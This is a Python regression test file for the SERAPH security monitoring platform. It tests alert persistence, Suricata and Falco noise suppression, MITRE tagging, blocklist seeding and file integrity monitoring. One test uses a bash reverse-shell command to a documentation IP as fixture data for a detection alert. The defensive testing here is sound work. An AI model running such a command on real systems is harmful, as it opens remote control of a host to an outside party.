"""PR #34 regression tests for SERAPH live regressions and host defense gaps."""

from __future__ import annotations

import asyncio
from pathlib import Path
from types import SimpleNamespace

import pytest
import re
try:
    import yaml
except ImportError:
    yaml = None


REPO_ROOT = Path(__file__).resolve().parents[2]


class _FakeCollection:
    def __init__(self, docs=None, fail_insert=False):
        self.docs = list(docs or [])
        self.fail_insert = fail_insert

    async def insert_one(self, doc):
        if self.fail_insert:
            raise RuntimeError("simulated mongo write failure")
        self.docs.append(dict(doc))
        return SimpleNamespace(inserted_id=doc.get("id", "fake_id"))

    async def update_one(self, flt, upd, upsert=False):
        for d in self.docs:
            if all(d.get(k) == v for k, v in flt.items()):
                if "$set" in upd:
                    d.update(upd["$set"])
                if "$inc" in upd:
                    for k, v in upd["$inc"].items():
                        d[k] = d.get(k, 0) + v
                return SimpleNamespace(upserted_id=None)
        if upsert:
            new_doc = dict(flt)
            new_doc.update(upd.get("$setOnInsert", {}))
            new_doc.update(upd.get("$set", {}))
            self.docs.append(new_doc)
            return SimpleNamespace(upserted_id=new_doc.get("domain", "new"))
        return SimpleNamespace(upserted_id=None)

    def find(self, query=None, projection=None):
        query = query or {}
        matched = []
        for d in self.docs:
            ok = True
            for k, v in query.items():
                if isinstance(v, dict):
                    if "$in" in v and d.get(k) not in v["$in"]:
                        ok = False
                    if "$ne" in v and d.get(k) == v["$ne"]:
                        ok = False
                    if "$exists" in v and v["$exists"] and k not in d:
                        ok = False
                elif d.get(k) != v:
                    ok = False
            if ok:
                matched.append(dict(d))

        class _Cursor:
            async def to_list(self, _limit):
                return matched

        return _Cursor()


class _FakeDB:
    def __init__(self, fail_alert_insert=False):
        self.alerts = _FakeCollection(fail_insert=fail_alert_insert)
        self.threats = _FakeCollection()
        self.incidents = _FakeCollection()
        self.blocked_domains = _FakeCollection()
        self.threat_intel = _FakeCollection()


# (a) End-to-end alert persistence without NameError
def test_telemetry_pipeline_persists_alert_without_name_error():
    from backend.telemetry_pipeline import TelemetryPipeline

    async def _run():
        db = _FakeDB()
        pipe = TelemetryPipeline(db=db, enable_es_indexing=False)
        res = await pipe.ingest_normalized_alert(
            {
                "source": "falco",
                "category": "runtime_intrusion",
                "title": "SERAPH reverse shell detected",
                "rule_name": "SERAPH Linux Reverse Shell Spawned",
                "message": "bash -i >& /dev/tcp/198.51.100.77/4444 0>&1",
                "severity": "critical",
                "process_name": "bash",
                "cmdline": "bash -i >& /dev/tcp/198.51.100.77/4444 0>&1",
                "host_id": "lenovo-host",
            },
            evaluate_sigma=True,
            correlate=False,
        )
        assert res["status"] == "created"
        assert len(db.alerts.docs) == 1
        stored = db.alerts.docs[0]
        assert stored["type"] == "runtime_intrusion"
        assert stored["created_at"]
        assert stored["mitre_technique"] == "T1059"
        assert len(db.threats.docs) == 1
        assert pipe.last_persisted_at is not None
        assert pipe.consecutive_errors == 0

    asyncio.run(_run())


# (b) Suricata Basic Auth NOT mis-tagged as T1486 ransomware / critical, and noise filtered
def test_suricata_basic_auth_not_ransomware_and_noise_suppressed():
    from backend.telemetry_pipeline import NoiseFilter, TelemetryPipeline, _mitre_for_event, _severity_from_suricata

    tech, tactic = _mitre_for_event(
        "suricata",
        "ET INFO Outgoing Basic Auth Base64 HTTP Password detected unencrypted",
        ["Potential Corporate Privacy Violation"],
    )
    assert tech != "T1486"
    assert tech == "T1552"
    assert tactic == "Credential Access"

    # Real ransomware still maps to T1486
    r_tech, r_tactic = _mitre_for_event("canary", "Ransomware file encryption activity detected")
    assert r_tech == "T1486"
    assert r_tactic == "Impact"

    # ET INFO with legacy severity 1 must NOT become critical
    suri_alert = {
        "signature_id": 2006380,
        "signature": "ET INFO Outgoing Basic Auth Base64 HTTP Password detected unencrypted",
        "category": "Potential Corporate Privacy Violation",
        "severity": 1,
        "metadata": {"signature_severity": ["Informational"]},
    }
    assert _severity_from_suricata(1, suri_alert) == "low"

    # Internal bridge Basic Auth (Arkime -> ES :9200) is suppressed
    pipe = TelemetryPipeline(enable_es_indexing=False)
    internal_ev = {
        "event_type": "alert",
        "src_ip": "172.28.0.1",
        "dest_ip": "172.28.0.8",
        "dest_port": 9200,
        "alert": suri_alert,
    }
    assert pipe.normalize_suricata_event(internal_ev) is None

    # External Basic Auth is NOT suppressed, stays low / T1552
    external_ev = {
        "event_type": "alert",
        "src_ip": "192.168.101.20",
        "dest_ip": "198.51.100.10",
        "dest_port": 80,
        "alert": suri_alert,
    }
    norm_ext = pipe.normalize_suricata_event(external_ev)
    assert norm_ext is not None
    assert norm_ext["severity"] == "low"
    assert norm_ext["mitre_technique"] == "T1552"

    # SID 2221034 suppressed
    sup, _ = NoiseFilter.should_suppress_suricata(
        {"alert": {"signature_id": 2221034, "signature": "SURICATA HTTP Request unrecognized authorization method", "severity": 3}}
    )
    assert sup is True

    # Falco pytest temp file and benign sensor packet-socket suppressed
    sup_pt, _ = NoiseFilter.should_suppress_falco(
        {"rule": "Drop and execute new binary in container", "output_fields": {"fd.name": "/tmp/pytest-of-byron/pytest-1/test.sh"}}
    )
    assert sup_pt is True
    sup_pkt, _ = NoiseFilter.should_suppress_falco(
        {"rule": "Packet socket created in container", "output_fields": {"proc.name": "capture", "container.name": "seraph-arkime-capture"}}
    )
    assert sup_pkt is True


# (c) /api/integrations/capabilities-status reports degraded on pipeline failure
def test_capabilities_status_reports_degraded_on_pipeline_error():
    from telemetry_pipeline import TelemetryPipeline, telemetry_pipeline
    from backend.routers.integrations import get_capabilities_status

    async def _run():
        db_fail = _FakeDB(fail_alert_insert=True)
        pipe = TelemetryPipeline(db=db_fail, enable_es_indexing=False)
        pipe._running = True
        with pytest.raises(RuntimeError):
            await pipe.ingest_normalized_alert(
                {"source": "test", "title": "boom", "severity": "high"},
                evaluate_sigma=False,
                correlate=False,
            )
        st = pipe.get_status()
        assert st["status"] == "degraded"
        assert st["healthy"] is False
        assert st["consecutive_errors"] == 1
        assert "simulated mongo write failure" in (st["last_error"] or "")

        prev_running = telemetry_pipeline._running
        prev_ce = telemetry_pipeline.consecutive_errors
        prev_err = telemetry_pipeline.last_error
        try:
            telemetry_pipeline._running = True
            telemetry_pipeline.consecutive_errors = 2
            telemetry_pipeline.last_error = "db down"
            res = await get_capabilities_status(current_user={"role": "admin"})
            tp_cap = res["active_capabilities"]["telemetry_pipeline"]
            assert tp_cap["status"] == "degraded"
            assert tp_cap["active_protection"] is False
            assert tp_cap["last_error"] == "db down"
        finally:
            telemetry_pipeline._running = prev_running
            telemetry_pipeline.consecutive_errors = prev_ce
            telemetry_pipeline.last_error = prev_err

    asyncio.run(_run())


# (d) Browser extension blocklist is non-empty and seeds MongoDB
def test_extension_blocklist_seeded_and_non_empty(monkeypatch):
    from backend.routers import extension as ext_router

    async def _run():
        db = _FakeDB()
        seeded = await ext_router.seed_baseline_blocklist(db)
        assert seeded >= 10
        assert len(db.blocked_domains.docs) >= 10

        db.alerts.docs.append({"severity": "high", "domain": "c2-live-alert.bad", "title": "Zeek DGA"})
        monkeypatch.setattr(ext_router, "get_db", lambda: db)
        res = await ext_router.get_blocklist()
        assert res["count"] >= 11
        doms = {d["domain"] for d in res["domains"]}
        assert "malware-test.com" in doms
        assert "c2-live-alert.bad" in doms

    asyncio.run(_run())


# (e) Falco YAML validity (valid priorities only) & Suricata threshold SID 2221034
def test_falco_and_suricata_tuning_configs_valid():
    valid_priorities = {"EMERGENCY", "ALERT", "CRITICAL", "ERROR", "WARNING", "NOTICE", "INFORMATIONAL", "DEBUG"}
    falco_path = REPO_ROOT / "config" / "falco_rules.local.yaml"
    assert falco_path.exists()
    raw_falco = falco_path.read_text(encoding="utf-8")
    if yaml is not None:
        items = yaml.safe_load(raw_falco)
        assert isinstance(items, list) and len(items) >= 5
        rules = [it for it in items if isinstance(it, dict) and "rule" in it]
        assert rules
        for r in rules:
            if "priority" in r:
                assert str(r["priority"]).upper() in valid_priorities, f"Invalid Falco priority: {r['priority']}"
    priorities = re.findall(r"^\s*priority:\s*(\S+)", raw_falco, flags=re.MULTILINE)
    assert priorities
    for pr in priorities:
        assert pr.upper() in valid_priorities, f"Invalid Falco priority: {pr}"
    assert "pg_isready" in raw_falco
    assert "priority: HIGH" not in raw_falco

    suri_path = REPO_ROOT / "config" / "suricata-threshold.config"
    assert suri_path.exists()
    raw_suri = suri_path.read_text(encoding="utf-8")
    assert "sig_id 2221034" in raw_suri
    assert "sig_id 2221010" in raw_suri


# (f) FIM host-path & periodic loop + YARA shared defaults + Agent auth/heartbeat wiring
def test_fim_periodic_and_agent_heartbeat_wiring(tmp_path):
    from backend.ransomware_protection import FileIntegrityMonitor

    async def _run():
        watched = tmp_path / "hosts"
        watched.write_text("127.0.0.1 localhost\n", encoding="utf-8")
        fim = FileIntegrityMonitor(watched_paths=[str(watched)])
        fim.start(poll_interval_seconds=0.05)
        try:
            st = fim.get_status()
            assert st["running"] is True
            assert st["baselined_files"] == 1
            await asyncio.sleep(0.08)
            assert fim.get_status()["scans_completed"] >= 1
        finally:
            await fim.stop()
        assert fim.get_status()["running"] is False

    asyncio.run(_run())

    app_src = (REPO_ROOT / "unified_agent" / "ui" / "web" / "app.py").read_text(encoding="utf-8")
    assert "SERAPH_AGENT_AUTH_FILE" in app_src
    assert "_maybe_autostart_monitoring_and_heartbeat" in app_src

    agent_src = (REPO_ROOT / "unified_agent" / "core" / "agent.py").read_text(encoding="utf-8")
    assert 'headers.get("X-Agent-Signature")' in agent_src

    from backend.threat_response import FirewallManager
    FirewallManager.configure_db(None)
